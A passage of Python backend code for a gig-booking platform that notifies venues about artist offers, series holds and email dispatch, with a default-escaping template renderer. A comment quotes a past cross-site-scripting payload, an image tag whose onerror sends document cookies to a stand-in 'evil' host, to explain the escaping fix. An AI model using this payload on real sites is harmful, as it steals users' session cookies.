        logger.warning(f"[HOLD] next-in-queue lookup failed gig={gig_id}: {_nq}")
    # 2026-11-25: "They have 24h to respond" was a literal, and so was
    # "the 24-hour window" below. The NEXT offer in a rotation does take
    # the gig's own column (`send_next_hold_offer` reads it), so that one
    # is the right source here -- but it is a setting, not a constant.
    _next_win = 24
    try:
        _nw = db.execute(
            text("""SELECT COALESCE(hold_offer_window_hours, 24) AS w
                    FROM gigs WHERE id = :gid"""),
            {"gid": gig_id}
        ).scalar()
        if _nw:
            _next_win = int(_nw)
    except Exception:
        pass
    # WHAT HAPPENS NEXT -- and at a hand-booking venue the answer is
    # NOTHING, which is the one thing this sentence never said.
    #
    # 2026-12-05, the owner, reading his own Activity Center after an
    # offer lapsed at Aztec: *"the comment 'We'll let you know when the
    # offer cycle finishes'...this venue doesn't have this feature, that
    # we go to the next artist automatically on the list."* He is right,
    # and it was worse than jargon: there was no cycle left to finish and
    # no email coming. `_mark_exhausted_and_notify` runs seconds later,
    # reads the SAME line-up marker, and deliberately sends nothing --
    # "open it up to all artists" is the single thing `venue_books`
    # exists to prevent. So the venue was promised a follow-up by one
    # function that another function had already decided to suppress,
    # and the night it was about sat there with nobody being asked.
    #
    # Hence `_hold_is_from_lineup`: one answer, read by the sentence and
    # by the sender it predicts. A promise about another branch has to
    # read that branch.
    if next_q:
        next_step_note = (f"We've moved on to {next_q['name']} on your list. "
                          f"They have {_window_label(_next_win)} to respond.")
    elif _hold_is_from_lineup(db, gig_id):
        next_step_note = (
            "Nobody else is being asked \u2014 the offer went to this artist "
            "only, and nothing happens to the date automatically. It is "
            "still yours to fill: open the gig's Gig Line-Up to pick "
            "another artist and send a new offer.")
    else:
        # The rotation really has run out, and `_mark_exhausted_and_notify`
        # really does mail the wrap-up with the venue's options -- so this
        # arm may still promise a follow-up. It no longer calls it a
        # "cycle", which is this codebase's word and not a venue's.
        next_step_note = ("That was the last artist on your list, so nobody "
                          "else is being asked. We'll follow up with your "
                          "options for this date.")
    vars_dict = {
        # The act type and lineup on every gig email (2026-11-15).
        # One helper, so a hold offer about an open gig names the
        # lineups on offer and an accept/decline names what was booked.
        **_gp.email_lineup_vars(db, gig_id, artist_id=artist_id),
        "artist_name": artist["name"] if artist else "An artist",
        # Human date, like every other transactional email (the Jul 2026
        # audit did this everywhere except here, where the venue got a
        # raw "2026-12-01" in the middle of a sentence).
        "date": _fmt_email_date(gig["date"]),
        "venue_id": gig["venue_id"],
        # No number: the window is whatever the venue chose for THIS
        # send, and the old wording ("within the 24-hour window") told a
        # venue that had picked a week that its act had a day.
        # "DID NOT", not "didn't" (2026-12-05). `_dispatch_template`
        # renders the SUBJECT through `_render`, the same escaping
        # substitution the body gets -- correct for HTML, where `&#39;`
        # displays as an apostrophe, and wrong for a subject line, where
        # it displays as `&#39;`. This variable is now in the subject, so
        # the apostrophe had to go rather than the one variable be split
        # into two spellings of the same fact.
        "decline_reason_phrase": ("declined" if reason == "declined"
                                  else "did not respond in time to"),
        "next_step_note": next_step_note,
        # THE ACT'S OWN WORDS, when they left any (2026-12-07). A
        # POSITIVE flag beside the text, because this renderer has no
        # `{{^var}}` pass and an inverted section mails as literal text
        # (CLAUDE.md). The note itself is plain text and is escaped by
        # the renderer like any other user value -- naming it `*_html`
        # would hand that job back here, and this string is typed by an
        # unauthenticated visitor.
        "artist_note_any": "1" if artist_note else "",
        "artist_note": artist_note or "",
    }
    for to_email in venue_users:
        _dispatch_template(db, to_email=to_email, template_key="hold_decline_venue", vars=vars_dict)
    # THE WORD "HOLD" IS THE ADDRESS, NOT THE LABEL (2026-12-05) -- the
    # same correction the Pending Offers banner's heading got on 12-02.
    # This row read *"Fifty Proof didn't respond in time to the hold"*:
    # `hold` is `hold_status`, `gig_waitlist`, `/hold/respond` -- internal
    # vocabulary on a line a venue reads. A venue holds nothing; it sent
    # an OFFER. And the row named no night, which on a venue with several
    # open dates is unanswerable without opening it.
    # The note goes in the ACTIVITY CENTER row too, not just the email:
    # a venue that works from the dashboard would otherwise have to go
    # back to its inbox to read why. Quoted so it reads as the act's
    # words rather than ours, and placed BEFORE the next-step sentence,
    # which is advice -- the reason is the news.
    _body = next_step_note
    if artist_note:
        _body = f"\u201c{artist_note}\u201d \u2014 {vars_dict['artist_name']}. {_body}"
    _create_venue_notification(db, gig["venue_id"],
        f"{vars_dict['artist_name']} {vars_dict['decline_reason_phrase']} "
        f"your offer \u2014 {_fmt_short_date(gig['date'])}",
        _body, gig_id=gig_id)


def _mark_series_exhausted_and_notify(db, recurring_group_id: str):
    """Series exhaustion (YELLOW #4 audit fix). When every artist_type
    bucket in a series has cycled through with no acceptances, flag
    every gig in the series with hold_status='exhausted' so the venue
    UI surfaces the resolve-exhausted action, and email the venue once.
    """
    from sqlalchemy import text
    db.execute(
        text("""UPDATE gigs SET hold_status = 'exhausted'
                WHERE recurring_group_id = :rgid AND hold_status = 'active'"""),
        {"rgid": recurring_group_id}
    )
    db.commit()
    # Nobody is being asked any more, so no act keeps a Respond link
    # (2026-12-01). Each decline and each expiry already clears its own
    # row, so by the time a series is exhausted this is usually a no-op --
    # it is here for the paths that mark a series spent WITHOUT going
    # through one of those, and because "exhausted" is the state in which
    # a live prompt is most obviously wrong.
    try:
        from backend.services.notification_service import clear_actioned
        for _r in db.execute(
                text("""SELECT DISTINCT wl.artist_id, wl.gig_id
                          FROM gig_waitlist wl JOIN gigs g ON g.id = wl.gig_id
                         WHERE g.recurring_group_id = :rgid
                           AND wl.source = 'hold'
                           AND wl.artist_id IS NOT NULL"""),
                {"rgid": recurring_group_id}).mappings().all():
            clear_actioned(db, "hold_offer", artist_id=_r["artist_id"],
                           gig_id=_r["gig_id"])
            clear_actioned(db, "hold_offer", artist_id=_r["artist_id"],
                           gig_is_null=True)
    except Exception as _ce:
        logger.warning("[HOLD] series %s exhausted but offer prompts stayed: "
                       "%s", recurring_group_id, _ce)
    venue_row = db.execute(
        text("""SELECT v.id as venue_id, v.venue_name,
                       MIN(g.date) as first_date, MAX(g.date) as last_date,
                       COUNT(DISTINCT g.id) as gig_count,
                       MIN(g.id) as anchor_gig_id
                FROM gigs g JOIN venues v ON v.id = g.venue_id
                WHERE g.recurring_group_id = :rgid
                GROUP BY v.id"""),
        {"rgid": recurring_group_id}
    ).mappings().first()
    if not venue_row:
        return
    venue_id = venue_row["venue_id"]
    msg = (f"Every artist on your hold list either declined or didn't respond. "
           f"{venue_row['gig_count']} date{'s' if venue_row['gig_count'] != 1 else ''} "
           f"({venue_row['first_date']} – {venue_row['last_date']}) need action.")
    _create_venue_notification(
        db, venue_id,
        "Series hold exhausted — action needed",
        msg,
        gig_id=int(venue_row["anchor_gig_id"])
    )
    logger.info(f"[SERIES_HOLD] rgid={recurring_group_id} exhausted — notified venue {venue_id}")


def _notify_venue_decline_series(db, recurring_group_id: str, artist_id: int,
                                 reason: str, artist_note: str = None):
    """Series-aware variant of _notify_venue_decline (YELLOW #2 audit
    fix). Says "the series of N dates" instead of naming a single date.
    Sends ONE email to the venue + ONE activity-center notification."""
    from sqlalchemy import text
    venue_row = db.execute(
        text("""SELECT v.id as venue_id, v.venue_name,
                       MIN(g.date) as first_date, MAX(g.date) as last_date,
                       COUNT(DISTINCT g.id) as gig_count,
                       MIN(g.id) as anchor_gig_id
                FROM gigs g
                JOIN venues v ON v.id = g.venue_id
                WHERE g.recurring_group_id = :rgid
                GROUP BY v.id"""),
        {"rgid": recurring_group_id}
    ).mappings().first()
    if not venue_row:
        return
    venue_id = venue_row["venue_id"]
    artist = db.execute(
        text("SELECT name FROM artists WHERE id = :aid"), {"aid": artist_id}
    ).mappings().first()
    venue_users = _venue_emails(db, venue_id)
    if not venue_users:
        return
    # Next artist in queue, scoped to the series
    next_q = db.execute(
        text("""SELECT a.name, MIN(wl.position) as pos
                FROM gig_waitlist wl
                JOIN artists a ON a.id = wl.artist_id
                JOIN gigs g ON g.id = wl.gig_id
                WHERE g.recurring_group_id = :rgid
                  AND wl.source = 'hold'
                  AND wl.offer_sent = 0 AND wl.offer_declined = 0
                GROUP BY wl.artist_id
                ORDER BY pos ASC LIMIT 1"""),
        {"rgid": recurring_group_id}
    ).mappings().first()
    # Same two literals as the per-gig notice (2026-11-25): the series'
    # own stored window, not a constant.
    _next_win = 24
    try:
        _nw = db.execute(
            text("""SELECT MAX(COALESCE(hold_offer_window_hours, 24)) AS w
                    FROM gigs WHERE recurring_group_id = :rgid"""),
            {"rgid": recurring_group_id}
        ).scalar()
        if _nw:
            _next_win = int(_nw)
    except Exception:
        pass
    if next_q:
        next_step_note = (f"We've moved on to {next_q['name']} on your list. "
                          f"They have {_window_label(_next_win)} to respond.")
    else:
        next_step_note = "That was the last artist on your list for this series. Check your gig pages to choose how to fill the remaining dates."
    aname = artist["name"] if artist else "An artist"
    decline_phrase = ("declined" if reason == "declined"
                      else "did not respond in time to")
    gc = int(venue_row["gig_count"] or 0)
    series_label = f"the series of {gc} dates ({venue_row['first_date']} – {venue_row['last_date']})"
    vars_dict = {
        "artist_name": aname,
        "date": series_label,  # template field reused — shows series range instead of single date
        "venue_id": venue_id,
        "decline_reason_phrase": decline_phrase,
        "next_step_note": next_step_note,
        # The act's own words (2026-12-07). Positive flag beside the
        # text -- this renderer has no `{{^var}}` pass.
        "artist_note_any": "1" if artist_note else "",
        "artist_note": artist_note or "",
    }
    for to_email in venue_users:
        _dispatch_template(db, to_email=to_email, template_key="hold_decline_venue", vars=vars_dict)
    _body = f"{gc} dates affected. {next_step_note}"
    if artist_note:
        _body = f"\u201c{artist_note}\u201d \u2014 {aname}. {_body}"
    _create_venue_notification(
        db, venue_id,
        f"{aname} {decline_phrase} the series offer",
        _body,
        gig_id=int(venue_row["anchor_gig_id"])
    )


def _notify_venue_exhausted(db, gig_id: int):
    from sqlalchemy import text
    gig = db.execute(
        text("""SELECT g.date, g.venue_id, v.venue_name FROM gigs g
                JOIN venues v ON v.id = g.venue_id WHERE g.id = :gid"""),
        {"gid": gig_id}
    ).mappings().first()
    venue_users = _venue_emails(db, gig["venue_id"])
    if not venue_users:
        return
    open_slots = _list_open_hold_slots(db, gig_id)
    tried = db.execute(
        text("""SELECT COUNT(*) FROM gig_waitlist
                WHERE gig_id = :gid AND source='hold' AND offer_sent = 1"""),
        {"gid": gig_id}
    ).scalar()
    if not open_slots:
        # All slots filled but waitlist still ran out — shouldn't happen
        # but be safe; nothing more to do.
        return

    # Booked slots — show artist + time + pay so the venue sees what
    # DID get filled before deciding to open/cancel the rest. Per user
    # request (Jun 2026) — was previously just a list of open slot
    # numbers.
    booked_slots = db.execute(
        text("""SELECT gs.slot_number, gs.start_time, gs.end_time, gs.pay,
                       gs.deal_type, gs.door_pct, gs.guarantee_cents,
                       a.name as artist_name
                FROM gig_slots gs
                LEFT JOIN artists a ON a.id = gs.artist_id
                WHERE gs.gig_id = :gid
                  AND gs.status IN ('booked','pending_contract','awaiting_venue_contract')
                ORDER BY gs.slot_number"""),
        {"gid": gig_id}
    ).mappings().all()

    def _pay_str(s):
        if (s.get("deal_type") or "flat").lower() == "door":
            gua = float(s.get("guarantee_cents") or 0) / 100.0
            gua_fmt = f"${int(gua)}" if gua == int(gua) else f"${gua:.2f}"
            return f"{gua_fmt} + {int(s.get('door_pct') or 0)}% door"
        p = float(s.get("pay") or 0)
        return f"${int(p)}" if p == int(p) else f"${p:.2f}"

    # HTML table rows — used by the {{booked_slots_html}} / {{open_slots_html}}
    # placeholders in the template. Two-column layout: slot + details.
    def _row(label, value):
        return (f'<tr>'
                f'<td style="padding:6px 0;font-size:14px;color:#6b7280;width:90px;">{label}</td>'
                f'<td style="padding:6px 0;font-size:14px;color:#111827;font-weight:500;">{value}</td>'
                f'</tr>')

    booked_rows_html = ""
    for s in booked_slots:
        time_str = f"{_fmt_time(s['start_time'])} – {_fmt_time(s['end_time'])}"
        artist = s.get("artist_name") or "—"
        pay = _pay_str(dict(s))
        booked_rows_html += _row(
            f"Slot {s['slot_number']}",
            f"<b>{artist}</b><br>"
            f'<span style="color:#6b7280;">{time_str} · </span>'
            f'<span style="color:#059669;font-weight:600;">{pay}</span>'
        )
    if not booked_rows_html:
        booked_rows_html = _row("Booked", "<i>None yet — every slot is still open.</i>")

    open_rows_html = ""
    for s in open_slots:
        time_str = f"{_fmt_time(s['start_time'])} – {_fmt_time(s['end_time'])}"
        pay = _pay_str(dict(s))
        open_rows_html += _row(
            f"Slot {s['slot_number']}",
            f'<span style="color:#6b7280;">{time_str} · </span>'
            f'<span style="color:#d97706;font-weight:600;">{pay}</span> '
            f'<span style="color:#dc2626;font-size:12px;">(needs an artist)</span>'
        )

    # Plain-text summary for notifications / older clients
    if len(open_slots) == 1:
        s = open_slots[0]
        summary = f"Slot {s['slot_number']} ({_fmt_time(s['start_time'])} – {_fmt_time(s['end_time'])})"
    else:
        summary = ", ".join(f"Slot {s['slot_number']}" for s in open_slots)

    vars_dict = {
        "venue_name": gig["venue_name"],
        "date": str(gig["date"]),
        "venue_id": gig["venue_id"],
        "open_slot_summary": summary,
        "open_slot_count": len(open_slots),
        "booked_slot_count": len(booked_slots),
        "booked_slots_html": booked_rows_html,
        "open_slots_html": open_rows_html,
        "artists_tried_count": int(tried or 0),
    }
    for to_email in venue_users:
        _dispatch_template(db, to_email=to_email, template_key="hold_exhausted_venue", vars=vars_dict)
    _create_venue_notification(db, gig["venue_id"],
        f"Your hold for {gig['date']} ran out",
        f"{tried} artist{'s' if tried != 1 else ''} tried, {summary} still open. Open it to all or cancel — your call.",
        gig_id=gig_id)


# ──────────────────────────────────────────────────────────────────────
# Lower-level helpers
# ──────────────────────────────────────────────────────────────────────


def _venue_emails(db, venue_id: int):
    """Return the venue owner + entity_users emails for notifications."""
    from sqlalchemy import text
    rows = db.execute(
        text("""SELECT u.email FROM users u
                JOIN venues v ON v.user_id = u.id WHERE v.id = :vid
                UNION
                SELECT u.email FROM users u
                JOIN entity_users eu ON eu.user_id = u.id
                WHERE eu.entity_type = 'venue' AND eu.entity_id = :vid"""),
        {"vid": venue_id}
    ).fetchall()
    return [r[0] for r in rows if r and r[0]]


def _create_venue_notification(db, venue_id: int, title: str, body: str, gig_id: int = None):
    """Drop an Activity Center notification for every user with venue access.

    `venue_id` is both the fan-out key and two columns on the row: the
    AUDIENCE (`entity_type`/`entity_id`, so the act's page does not show
    the venue's second-person copy) and the CONTEXT (`venue_id`, which is
    what the Activity Center hyperlinks the venue's name off). Neither was
    written until 2026-11-28 -- the same omission as its artist-side
    sibling above.
    """
    try:
        from backend.services.notification_service import notify_venue_team
        notify_venue_team(db, int(venue_id), "hold_update", title, body,
                          gig_id=gig_id)
        db.commit()
    except Exception as e:
        logger.warning(f"[HOLD] in-app notification failed for venue={venue_id}: {e}")


def _dispatch_template(db, to_email: str, template_key: str, vars: dict,
                       venue_id=None):
    """Render a template from the email_templates table + send via SMTP.
    Logs failures loudly so the existing log→email alert pipeline can
    pick them up.

    `venue_id` IS THE DEMO GUARD, and it is passed at the ARTIST-facing
    call sites only (2026-12-04).

    This function is the single transport for every hold offer, every
    series offer and all nine of `venue_lineup`'s artist notices, and
    none of them had ever asked whose venue the gig belonged to. At a
    venue flagged `is_test` that is an offer, an ask or a date-removed
    notice landing in a real musician's inbox about a room that does not
    exist -- the same leak `routes/gigs.fire_cancelled_gig_blast` paid
    for the same day, and `services/demo_mail` has existed since
    2026-11-12 to stop it.

    Passed here rather than resolved from `vars`, because a template
    variable is presentation and this is a delivery decision; and passed
    per CALL SITE rather than always, because four of the fourteen sites
    mail the VENUE'S OWN TEAM (`hold_decline_venue`,
    `hold_exhausted_venue`, `hold_offer_slot_gone_venue`) and a demo
    venue's own mail belongs to the people running the demo. Omitting it
    is therefore a real decision and not a default --
    `tests/test_demo_venue_never_mails_real_artists.py` keeps the
    registry, so a new site has to declare which it is.

    Recipient resolution is untouched: the caller still fans out to every
    address on the act and the log still names them. Only DELIVERY moves.
    """
    from sqlalchemy import text
    _label_for = None
    if venue_id:
        try:
            from backend.services import demo_mail as _dm
            _redirect = _dm.redirect_for_venue(db, venue_id)
        except Exception as _de:
            # Never fail a send on this check -- but never guess "deliver"
            # either. A demo venue is the case this exists for, so an
            # unreadable answer holds the message.
            logger.error("[HOLD] demo-venue check failed venue=%s for %s -> "
                         "%s: %s - not sending", venue_id, template_key,
                         to_email, _de)
            return
        if _redirect is False:
            logger.error("[HOLD] venue %s is a demo and there is no admin "
                         "address to redirect to - %s to %s not sent",
                         venue_id, template_key, to_email)
            return
        if _redirect:
            logger.info("[HOLD] venue %s is a demo - %s delivered to %s "
                        "instead of %s", venue_id, template_key,
                        _redirect, to_email)
            _label_for = (_dm.label(vars.get("artist_name"), to_email)
                          if isinstance(vars, dict) else _dm.label(None, to_email))
            to_email = _redirect
    try:
        tpl = db.execute(
            text("SELECT subject, body FROM email_templates WHERE template_key = :k"),
            {"k": template_key}
        ).mappings().first()
        if not tpl:
            logger.error(f"[HOLD] template missing: {template_key}")
            return
        # The FOURTH renderer (2026-11-21). `email_service`,
        # `backend/scheduler.py` and `payout_scheduler.py` all strip the
        # "$" in front of a value that is exactly `gig_pay.PAY_TBD`,
        # because "${{pay}}" is the platform-wide template convention and
        # "$TBD" is a currency with a name. This one did not, and it never
        # showed: the hold-offer templates build their own pay cells in
        # Python with the sign already on, so none of them wrote
        # "${{pay}}". `venue_availability_nudge` is the first template
        # through this path that does.
        #
        # BEFORE `_render`, not after. It matches the literal "${{pay}}",
        # which no longer exists once the placeholder is substituted -- so
        # the same two lines placed after the render are a silent no-op
        # that looks exactly like the fix.
        from backend.email_service import strip_dollar_before_tbd as _sdbt
        subject = _render(_sdbt(tpl["subject"], vars), vars)
        body = _render(_sdbt(tpl["body"], vars), vars)
        if _label_for:
            # Name who it was really for, so a redirected inbox reads as a
            # list rather than a pile of identical messages. AFTER the
            # render, or the prefix goes through the escaper.
            subject = _label_for + subject
        from backend.scheduler import get_smtp_settings, send_email
        # SMTP settings reader wants a raw cursor. Jul 1 2026 Postgres R1:
        # use get_db_connection so this works on both engines.
        from backend.db import get_db_connection
        rc = get_db_connection()
        try:
            smtp = get_smtp_settings(rc.cursor())
            if not smtp:
                logger.error(f"[HOLD] SMTP not configured — can't send {template_key} to {to_email}")
                return
            # `template_key` is already resolved here, and `send_email`
            # has accepted it since `email_log` began -- passing it is what
            # puts the row in that table under the template it came from.
            # Without it every hold offer, reminder and decline logged with
            # a NULL `template_key`, which is 27 of the 153 unattributed
            # rows found on 2026-12-26.
            ok = send_email(smtp, to_email, subject, body,
                            template_key=template_key)
            if not ok:
                logger.error(f"[HOLD] SMTP send FAILED for {template_key} → {to_email}")
        finally:
            rc.close()
    except Exception as e:
        logger.error(f"[HOLD] dispatch failed for {template_key} → {to_email}: {e}")


# Tiny Mustache-style renderer. Supports {{var}} and {{#var}}…{{/var}}
# blocks for conditional sections (used by templates like {{#title}}…).
#
# HTML-escape by default (Jul 2026 full-site audit — E-C1): every hold
# email template body carries `{{artist_name}}` / `{{venue_name}}` /
# `{{title}}` interpolations that reach a real inbox. Without escaping,
# an artist named `<img src=x onerror=fetch('//evil?c='+document.cookie)>`
# rendered live in every venue's inbox on accept/decline. Keys ending
# in `_html` (e.g. `body_html`, `cta_html`) skip escaping — that's the
# opt-out for a value the caller has already sanitized / composed.
# The suffix rule is the shared one, imported below with the key set.

# Keys that are COMPOSED HTML but whose names predate that suffix rule.
#
# 2026-11-22: `slots_table_rows` is built in Python as a block of `<tr>`s
# and dropped into `hold_offer_artist`, `hold_offer_reminder_artist` and
# now `venue_availability_nudge`. It does not end in `_html`, so it was
# being escaped -- every multi-slot hold offer has been mailing artists a
# literal `&lt;tr&gt;&lt;td ...` block where the slot table should be,
# since the day that template shipped. Found while building the nudge's
# per-slot rows, which hit it immediately.
#
# An explicit SET rather than adding a `_rows` suffix: this list is the
# opt-out from HTML escaping in an email that carries artist and venue
# names, and the escaping exists because an artist called
# `<img src=x onerror=...>` once rendered live in every venue's inbox
# (the Jul 2026 audit note above). A suffix rule would silently exempt the
# next `_rows` key somebody adds, which may well interpolate a name. Every
# member here is composed entirely in Python from times and figures.
#
# Renaming the variable to `slots_table_rows_html` would be the tidier
# fix and is the wrong one: admin can edit these templates, the DB copy is
# what actually sends, and a stored copy still saying
# `{{slots_table_rows}}` would render empty.
# 2026-11-22: `dates_table_rows` joins it, for `venue_availability_multi_ask`
# -- one block per NIGHT rather than per slot, same contract. It carries a
# per-date link and a gig title, and the title is the one interpolated
# value in it, so `_multi_ask_vars` escapes that itself with `html.escape`
# before it reaches here. Anything added to this set has to do the same:
# membership means "this string is already safe", not "escaping is
# optional".
#
# 2026-11-24: `venue_address_link` was the third. It has been on the
# `email_service` and `scheduler.py` lists since May 2026 and was never on
# this one, so every hold offer and availability nudge mailed the artist a
# literal `<a href="https://www.google.com/maps/...">11119 Johnson
# Drive</a>` in its Address row. Which is the whole argument for not
# keeping a fourth private copy: this set now EXTENDS the shared one in
# `backend/email_html_safe.py`, so a key the other renderers already trust
# cannot go missing here again.
#
# 2026-12-01: this renderer was the only one of the three that honored the
# SUFFIXES as well as the named set, which is why its copy of the rule is
# now `is_safe_key` and so are the other two. The other way round -- a
# renderer trusting the names and ignoring the suffixes -- had 26 composed
# template variables being escaped, and mailed the admin message pair's
# `body_html` and `history_html` and the multi-date blast's
# `gigs_list_html` out as literal markup.
from backend.email_html_safe import (
    HTML_SAFE_KEYS as _SHARED_HTML_SAFE_KEYS,
    HTML_SAFE_SUFFIXES as _HTML_SAFE_UNESCAPED_SUFFIXES_SHARED,
    is_safe_key as _gh_is_safe_key,
)

_HTML_SAFE_UNESCAPED_KEYS = _SHARED_HTML_SAFE_KEYS
_HTML_SAFE_UNESCAPED_SUFFIXES = _HTML_SAFE_UNESCAPED_SUFFIXES_SHARED

def _escape_html(s: str) -> str:
    return (str(s)
            .replace("&", "&amp;").replace("<", "&lt;").replace(">", "&gt;")
            .replace('"', "&quot;").replace("'", "&#39;"))

def _render(template: str, vars: dict) -> str:
    if template is None:
        return ""
    out = template
    # Conditional blocks first so {{var}} substitutions inside are
    # respected.
    def _block(match):
        key = match.group(1)
        inner = match.group(2)
        v = vars.get(key)
        if v:
            return _render(inner, vars)
        return ""
    out = re.sub(r"\{\{#([a-zA-Z0-9_]+)\}\}([\s\S]*?)\{\{/\1\}\}", _block, out)
    for k, v in vars.items():
        if v is None:
            val = ""
        elif _gh_is_safe_key(k):
            # Caller marked this key as pre-composed/URL — trust it.
            val = str(v)
        else:
            val = _escape_html(v)
        out = out.replace("{{" + k + "}}", val)
    return out


def _fmt_time(t):
    """'19:00' or '19:00:00' → '7:00 PM'. Returns input on parse error."""
    if not t:
        return ""
    s = str(t).strip()
    if not s or ":" not in s:
        return s
    parts = s.split(":")
    try:
        h = int(parts[0])
        m = parts[1] if len(parts) > 1 else "00"
        ampm = "PM" if h >= 12 else "AM"
        h12 = h % 12 or 12
        return f"{h12}:{m} {ampm}"
    except Exception:
        return s


# ──────────────────────────────────────────────────────────────────────
# Series-level Hold (Jul 2026 — Phase 5)
# ──────────────────────────────────────────────────────────────────────
#
# Sibling rotation that operates ACROSS a recurring_group_id instead of
# per-gig. Reuses the same gig_waitlist table: every gig instance in the
# series has the same artist_id list staged at gig-create time
# (defer_kickoff=True so per-gig rotations don't fire). The series-start
# endpoint then fans out ONE bundled offer per artist — same offer_token
# value written to every row that artist owns in the series, so a single
# email + single modal covers all dates.
#
# Per-artist-type parallelism is preserved within the series: a series
# whose gigs mix Live Band + DJ slots fires offers to LB1 AND DJ1 at
# the same time, each seeing only the dates with slots matching their
# type that they could actually book.

def start_series_hold(db, recurring_group_id: str,
                      send_email: Optional[bool] = None) -> list:
    """Kickoff endpoint for a series hold. Called once after the
    frontend has POSTed every gig instance of a recurring series
    (with hold_artist_ids set on each). Fires the FIRST round of
    bundled offers — one per artist-type bucket, parallel.

    Returns the list of artist_ids offered this call. Empty list if
    every bucket is in-flight or exhausted.
    """
    from sqlalchemy import text
    # Determine the union of open slot artist_types across the series.
    # One bucket per type, mirroring the single-gig parallel rotation.
    open_types = db.execute(
        text("""SELECT DISTINCT gs.artist_type
                FROM gig_slots gs
                JOIN gigs g ON g.id = gs.gig_id
                WHERE g.recurring_group_id = :rgid
                  AND gs.status = 'open'
                  AND gs.artist_type IS NOT NULL"""),
        {"rgid": recurring_group_id}
    ).mappings().all()
    if not open_types:
        return []
    # 2026-11-20: a drafted series must not send its bundled offer, for
    # the same reason a drafted single gig must not. `create_gig` defers
    # the kickoff and `_publish_gig_ids` fires it; this is the belt for
    # the OTHER caller, the `/api/series/{id}/hold/start` endpoint the
    # frontend hits after POSTing every occurrence -- which it does
    # whether or not the venue ticked Save as Draft.
    _drafted = db.execute(
        text("""SELECT COUNT(*) FROM gigs
                WHERE recurring_group_id = :rgid
                  AND COALESCE(is_draft, 0) = 1"""),
        {"rgid": recurring_group_id}
    ).scalar() or 0
    if int(_drafted):
        logger.info(
            f"[HOLD] series {recurring_group_id} is still a draft "
            f"({_drafted} unpublished) — deferring the bundled offer "
            f"until publish")
        return []
    offered = []
    for ot in open_types:
        aid = _send_next_series_offer_for_type(
            db, recurring_group_id, ot["artist_type"], send_email=send_email
        )
        if aid:
            offered.append(aid)
    return offered


def _send_next_series_offer_for_type(db, recurring_group_id: str,
                                     artist_type: str,
                                     send_email: Optional[bool] = None) -> Optional[int]:
    """Advance ONE bucket (one artist_type) of a series hold rotation.

    Looks for an in-flight offer for an artist of this type across the
    series — if found, skip (already running). Otherwise pick the
    lowest-position artist of this type with no in-flight offer and
    no series-wide decline, generate a shared offer_token, stamp every
    gig_waitlist row that artist owns in the series with it, and fire
    one bundled email.

    Returns the artist_id offered, or None if the bucket is exhausted
    (no remaining candidates of this type in the series).
    """
    from sqlalchemy import text
    # In-flight check: any artist of this type with an unresolved offer
    # on ANY gig in the series? Series tokens are shared across the
    # artist's rows, so checking just one of their rows is enough.
    in_flight = db.execute(
        text("""SELECT wl.artist_id FROM gig_waitlist wl
                JOIN artists a ON a.id = wl.artist_id
                JOIN gigs g ON g.id = wl.gig_id
                WHERE g.recurring_group_id = :rgid
                  AND wl.source = 'hold'
                  AND wl.offer_sent = 1 AND wl.offer_declined = 0
                  AND a.artist_type = :t
                LIMIT 1"""),
        {"rgid": recurring_group_id, "t": artist_type}
    ).first()
    if in_flight:
        return None
    # Next un-offered artist of this type. Position is set per-row at
    # gig create time but is the same across the series (every gig got
    # the same artist_ids list in the same order). We pick by MIN
    # position to be safe.
    row = db.execute(
        text("""SELECT wl.artist_id, MIN(wl.position) as min_pos
                FROM gig_waitlist wl
                JOIN artists a ON a.id = wl.artist_id
                JOIN gigs g ON g.id = wl.gig_id
                WHERE g.recurring_group_id = :rgid
                  AND wl.source = 'hold'
                  AND wl.offer_sent = 0 AND wl.offer_declined = 0
                  AND a.artist_type = :t
                GROUP BY wl.artist_id
                ORDER BY min_pos ASC LIMIT 1"""),
        {"rgid": recurring_group_id, "t": artist_type}
    ).mappings().first()
    if not row:
        # YELLOW #4 audit: bucket exhausted — notify the venue. Only
        # fire the email if EVERY other bucket is also exhausted (no
        # in-flight offers, no remaining candidates) so the venue
        # gets one "series fully exhausted" email at the right time.
        _any_active = db.execute(
            text("""SELECT 1 FROM gig_waitlist wl
                    JOIN gigs g ON g.id = wl.gig_id
                    WHERE g.recurring_group_id = :rgid
                      AND wl.source = 'hold'
                      AND wl.offer_sent = 1 AND wl.offer_declined = 0
                    LIMIT 1"""),
            {"rgid": recurring_group_id}
        ).first()
        _any_queued = db.execute(
            text("""SELECT 1 FROM gig_waitlist wl
                    JOIN gigs g ON g.id = wl.gig_id
                    WHERE g.recurring_group_id = :rgid
                      AND wl.source = 'hold'
                      AND wl.offer_sent = 0 AND wl.offer_declined = 0
                    LIMIT 1"""),
            {"rgid": recurring_group_id}
        ).first()
        if not _any_active and not _any_queued:
            try:
                _mark_series_exhausted_and_notify(db, recurring_group_id)
            except Exception as _e:
                logger.warning(f"[SERIES_HOLD] exhausted-notify failed rgid={recurring_group_id}: {_e}")
        return None
    artist_id = int(row["artist_id"])
    # Email/window preferences come from any gig in the series (they
    # were set at create time and are uniform). Grab the earliest.
    gig_pref = db.execute(
        text("""SELECT COALESCE(hold_offer_window_hours, 24) as win,
                       COALESCE(hold_email_artists, 1) as email_on,
                       id as anchor_gig_id
                FROM gigs WHERE recurring_group_id = :rgid
                ORDER BY date ASC LIMIT 1"""),
        {"rgid": recurring_group_id},
    ).mappings().first()
    win = gig_pref["win"] if gig_pref else 24
    if send_email is None:
        send_email = bool(int(gig_pref["email_on"] or 0)) if gig_pref else True
    # Shared series offer token — written to EVERY row this artist owns
    # in the series. Email/modal lookups resolve token -> all rows.
    token = secrets.token_urlsafe(24)
    # Python-computed expires_at (#20 audit fix: Postgres compat).
    from datetime import datetime as _dt2, timedelta as _td2
    _expires_at = (_dt2.utcnow() + _td2(hours=int(win or 24))).strftime("%Y-%m-%d %H:%M:%S")
    db.execute(
        text("""UPDATE gig_waitlist
                SET offer_sent = 1,
                    offer_sent_at = CURRENT_TIMESTAMP,
                    offer_expires_at = :exp,
                    offer_token = :tok,
                    notified = 1,
                    notified_at = CURRENT_TIMESTAMP
                WHERE artist_id = :aid
                  AND source = 'hold'
                  AND offer_sent = 0
                  AND offer_declined = 0
                  AND gig_id IN (
                    SELECT id FROM gigs WHERE recurring_group_id = :rgid
                  )"""),
        {"aid": artist_id, "tok": token, "exp": _expires_at,
         "rgid": recurring_group_id},
    )
    db.commit()
    logger.info(
        f"[SERIES_HOLD] rgid={recurring_group_id} offered to artist={artist_id} "
        f"bucket={artist_type!r} token={token[:8]}..."
    )
    if send_email:
        try:
            _send_series_hold_offer_email(
                db, recurring_group_id=recurring_group_id,
